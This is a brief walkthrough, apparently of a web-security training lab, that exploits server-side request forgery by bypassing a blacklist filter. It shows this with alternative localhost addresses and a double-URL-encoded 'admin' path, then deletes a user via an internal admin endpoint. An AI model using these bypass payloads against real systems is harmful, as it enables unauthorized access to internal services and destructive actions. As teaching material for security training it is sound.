## Lab: SSRF with blacklist-based input filter
Delete user `carlos` by using the admin interface.


## Steps:
1. Invoke `/product/stock/` API and observe the parameter `stockApi`
   ![alt text](image-4.png)
2. Send it to **Burp Repeater**. Decode the URL.
`http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`. 
3. Change the URL to `stockApi=http://localhost/`. It's **blocked**.
4. Change the URL to `stockApi=http://127.0.0.1/`. It's **blocked**.
5. Change the URL to `stockApi=http://127.1/`. It **works**.
6. You can also try the decimal version of `127.0.0.1` which is `2130706433`
   ![alt text](image-5.png)
7. However `stockApi=http://127.1/admin` is responding `404`. Try double encoding URL `stockApi=http://127.1/admin`
   - First encode `http://127.1/%61dmin`
   - Double encode `http://127.1/%25%36%31dmin`
   - Backend is using a blaclist for string `admin`
8. Invoke `stockApi=http://127.1/%25%36%31dmin/delete?username=carlos`, **it succeeds**!